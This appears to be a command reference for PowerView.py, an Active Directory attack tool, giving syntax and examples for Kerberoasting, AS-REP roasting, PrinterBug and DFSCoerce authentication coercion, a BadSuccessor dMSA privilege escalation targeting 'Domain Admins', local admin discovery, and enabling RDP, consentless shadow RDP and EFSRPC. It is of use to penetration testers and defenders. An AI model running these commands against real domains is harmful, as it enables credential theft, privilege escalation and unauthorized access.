### `ConvertFrom-SID`

**Description**

Convert a given security identifier (SID) to user/group name.

**Aliases**

None

**Syntax**

```bash
PV > ConvertFrom-SID
-NoCache       -ObjectSID     -OutFile       -Server
```

**Examples**

```bash
PV > ConvertFrom-SID -ObjectSID S-1-5-21-xxx-512
PV > ConvertFrom-SID S-1-5-21-xxx-512
```

**Parameters**

```bash
# With Argument
-ObjectSID = (required)
-Server =
-OutFile =

# No Argument
-NoCache
```

### `ConvertFrom-UACValue`

**Description**

Converts a UAC int value to human readable form.

**Aliases**

None

**Syntax**

```bash
PV > ConvertFrom-UACValue
-OutFile       -TableView     -Value
```

**Examples**

```bash
PV > ConvertFrom-UACValue -Value 66048
PV > ConvertFrom-UACValue 512
```

**Parameters**

```bash
# With Argument
-Value = (required)
-OutFile =

# No Argument
-TableView
```

### `Get-NamedPipes`

**Description**

List out Named Pipes for a specific computer.

**Aliases**

None

**Syntax**

```bash
PV > Get-NamedPipes
-Computer      -ComputerName  -Count         -MaxThreads    -Name          -OutFile       -Server        -TableView     -Timeout
```

**Examples**

```bash
PV > Get-NamedPipes -Computer DC01
PV > Get-NamedPipes -Computer DC01 -Name sqlsvc
```

**Parameters**

```bash
# With Argument
-Name =
-Computer = (required, or -ComputerName)
-ComputerName = (required, or -Computer)
-Server =
-OutFile =
-Timeout = (default 5)
-MaxThreads = (default 10)

# No Argument
-TableView
-Count
```

### `Invoke-Kerberoast`

**Description**

Requests kerberos ticket for a specified service principal name (SPN).

**Aliases**

None

**Syntax**

```bash
PV > Invoke-Kerberoast
-Count         -Identity      -LDAPFilter    -NoCache       -NoWrap        -Opsec         -OutFile       -Select        -Server        -SortBy        -TableView     -Where
```

**Examples**

```bash
PV > Invoke-Kerberoast
PV > Invoke-Kerberoast -Identity svc_sql
PV > Invoke-Kerberoast -Opsec
```

**Parameters**

```bash
# With Argument
-Identity =
-LDAPFilter =
-Server =
-Select =
-Where =
-SortBy =
-OutFile =

# No Argument
-Opsec
-TableView
-Count
-NoWrap
-NoCache
```

### `Invoke-ASREPRoast`

**Description**

Find ASREPRoastable users and request AS-REQ without preauth.

**Aliases**

None

**Syntax**

```bash
PV > Invoke-ASREPRoast
-Count         -Identity      -NoCache       -NoWrap        -OutFile       -SearchBase    -Select        -Server        -SortBy        -TableView
```

**Examples**

```bash
PV > Invoke-ASREPRoast
PV > Invoke-ASREPRoast -Identity testuser
```

**Parameters**

```bash
# With Argument
-Identity =
-SearchBase =
-Server =
-Select =
-SortBy =
-OutFile =

# No Argument
-TableView
-Count
-NoWrap
-NoCache
```

### `Invoke-PrinterBug`

**Description**

Triggers the MS-RPRN RpcRemoteFindFirstPrinterChangeNotificationEx function to coerce authentication.

**Aliases**

None

**Syntax**

```bash
PV > Invoke-PrinterBug
-Count         -Listener      -NoWrap        -OutFile       -Select        -Server        -SortBy        -TableView     -Target        -Where
```

**Examples**

```bash
PV > Invoke-PrinterBug -Target DC01 -Listener 10.10.10.5
```

**Parameters**

```bash
# With Argument
-Target = (required)
-Listener = (required)
-Server =
-OutFile =
-Select =
-Where =
-SortBy =

# No Argument
-TableView
-Count
-NoWrap
```

### `Invoke-DFSCoerce`

**Description**

Coerces machine account authentication via MS-DFSNM.

**Aliases**

None

**Syntax**

```bash
PV > Invoke-DFSCoerce
-Count         -Listener      -NoWrap        -OutFile       -Select        -Server        -SortBy        -TableView     -Target        -Where
```

**Examples**

```bash
PV > Invoke-DFSCoerce -Target DC01 -Listener 10.10.10.5
```

**Parameters**

```bash
# With Argument
-Target = (required)
-Listener = (required)
-Server =
-OutFile =
-Select =
-Where =
-SortBy =

# No Argument
-TableView
-Count
-NoWrap
```

### `Invoke-MessageBox`

**Description**

Send a message box to a remote computer terminal session.

**Aliases**

None

**Syntax**

```bash
PV > Invoke-MessageBox
-Computer      -ComputerName  -Count         -Hash          -Message       -OutFile       -Password      -Server        -SessionId     -TableView     -Title         -Username
```

**Examples**

```bash
PV > Invoke-MessageBox -Computer DC01 -Title "Alert" -Message "System maintenance"
```

**Parameters**

```bash
# With Argument
-Computer = (required, or -ComputerName)
-ComputerName = (required, or -Computer)
-Username =
-Password =
-Hash =
-SessionId =
-Title = (required)
-Message = (required)
-Server =
-OutFile =

# No Argument
-TableView
-Count
```

### `Invoke-BadSuccessor`

**Description**

Exploits dMSA successor relationship for privilege escalation.

**Aliases**

```bash
PV > Invoke-DMSASync
```

**Syntax**

```bash
PV > Invoke-BadSuccessor
-BaseDN        -Count         -DMSAName      -Force         -NoCache       -NoDelete      -OutFile       -PrincipalAllowed -Server     -TableView     -TargetIdentity
```

**Examples**

```bash
PV > Invoke-BadSuccessor -DMSAName "evil_dmsa" -TargetIdentity "Domain Admins"
```

**Parameters**

```bash
# With Argument
-DMSAName =
-PrincipalAllowed =
-TargetIdentity =
-BaseDN =
-Server =
-OutFile =

# No Argument
-Force
-TableView
-Count
-NoCache
-NoDelete
```

### `Find-LocalAdminAccess`

**Description**

Finds computers on the local domain where the current user has Local Administrator access.

**Aliases**

None

**Syntax**

```bash
PV > Find-LocalAdminAccess
-Computer      -ComputerName  -Count         -Hash          -NoCache       -NoResolve     -OutFile       -Password      -Server        -TableView     -Username
```

**Examples**

```bash
PV > Find-LocalAdminAccess
PV > Find-LocalAdminAccess -Computer DC01
```

**Parameters**

```bash
# With Argument
-Computer =
-ComputerName =
-Username =
-Password =
-Hash =
-Server =
-OutFile =

# No Argument
-NoResolve
-TableView
-Count
-NoCache
```

### `Enable-RDP`

**Description**

Enable Remote Desktop on a remote computer via registry.

**Aliases**

None

**Syntax**

```bash
PV > Enable-RDP
-Computer              -DisableRestrictedAdmin -NoVerify
```

**Examples**

```bash
PV > Enable-RDP -Computer DC01
```

**Parameters**

```bash
# With Argument
-Computer = (required)

# No Argument
-NoVerify
-DisableRestrictedAdmin
```

### `Disable-RDP`

**Description**

Disable Remote Desktop on a remote computer via registry.

**Aliases**

None

**Syntax**

```bash
PV > Disable-RDP
-Computer      -NoVerify
```

**Examples**

```bash
PV > Disable-RDP -Computer DC01
```

**Parameters**

```bash
# With Argument
-Computer = (required)

# No Argument
-NoVerify
```

### `Enable-ShadowRDP`

**Description**

Enable shadow RDP (allow connecting to existing sessions without consent).

**Aliases**

None

**Syntax**

```bash
PV > Enable-ShadowRDP
-Computer
```

**Examples**

```bash
PV > Enable-ShadowRDP -Computer DC01
```

**Parameters**

```bash
# With Argument
-Computer = (required)

# No Argument
```

### `Disable-ShadowRDP`

**Description**

Disable shadow RDP.

**Aliases**

None

**Syntax**

```bash
PV > Disable-ShadowRDP
-Computer
```

**Examples**

```bash
PV > Disable-ShadowRDP -Computer DC01
```

**Parameters**

```bash
# With Argument
-Computer = (required)

# No Argument
```

### `Enable-EFSRPC`

**Description**

Enable EFS over RPC on target.

**Aliases**

None

**Syntax**

```bash
PV > Enable-EFSRPC
-Computer      -Port
```

**Examples**

```bash
PV > Enable-EFSRPC -Computer DC01
```

**Parameters**

```bash
# With Argument
-Computer = (required)
-Port = (default 135)

# No Argument
```
